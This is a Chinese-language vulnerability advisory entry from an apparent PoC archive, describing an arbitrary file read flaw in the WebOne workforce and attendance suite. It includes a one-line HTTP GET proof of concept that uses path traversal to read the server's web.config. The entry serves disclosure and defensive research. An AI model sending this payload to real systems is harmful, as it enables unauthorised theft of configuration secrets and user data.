---
title: WebOne 劳动力与考勤管理套件 /webForms/Download/DownloadFile.aspx 文件读取漏洞
cve: ''
severity: 高危
type: 文件读取,HW-2025
vendor: ''
product: WebOne
published: '2025-07-03'
poc: Public
language: http
source: https://gobysec.net/updates#WebOne
biupoc_url: https://poc.biu.life/ti/2nHZcdlQrR5Ztik63GYhSxzinYyXpZPge7ZHCqRGQJN_34N-FMAl3YO82vG6geWxoR6GVhtJtKnv9kVl-zwyZBP77-bRouPjxf3afn76Yh2mGhTZz3KndNnY8m89obCsQrszvJ-6x2PJFHY7i_MXPtU
references:
- https://github.com/kk12-30/2025hvv
- https://adg.csdn.net/694cfdbb5b9f5f31781ac04d.html
- https://nosec.org/m/share/5888.html
- https://www.mhtsec.com/807/
- https://gobysec.net/sale
---

# WebOne 劳动力与考勤管理套件 /webForms/Download/DownloadFile.aspx 文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/2nHZcdlQrR5Ztik63GYhSxzinYyXpZPge7ZHCqRGQJN_34N-FMAl3YO82vG6geWxoR6GVhtJtKnv9kVl-zwyZBP77-bRouPjxf3afn76Yh2mGhTZz3KndNnY8m89obCsQrszvJ-6x2PJFHY7i_MXPtU) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：文件读取,HW-2025
- **影响产品**：WebOne
- **收录日期**：2025-07-03
- **PoC 状态**：Public

## 描述

WebOne 劳动力与考勤管理套件是一款用于企业劳动力与考勤管理的软件。该套件的 /webForms/Download/DownloadFile.aspx 接口存在任意文件读取漏洞，攻击者可以通过构造恶意参数读取服务器上的任意文件，可能导致敏感信息泄露，如配置文件和用户数据等。此漏洞对企业的业务安全和数据隐私构成严重威胁。

## PoC

```http
GET /webForms/Download/DownloadFile.aspx?fileid=/../../web.config&flag=report HTTP/1.1
```

独立文件：[`pocs/2025/2025_webone-劳动力与考勤管理套件-webforms-download-downloadfile-aspx-文件读取漏洞.http`](../../pocs/2025/2025_webone-劳动力与考勤管理套件-webforms-download-downloadfile-aspx-文件读取漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#WebOne
- https://github.com/kk12-30/2025hvv
- https://adg.csdn.net/694cfdbb5b9f5f31781ac04d.html
- https://nosec.org/m/share/5888.html
- https://www.mhtsec.com/807/
- https://gobysec.net/sale
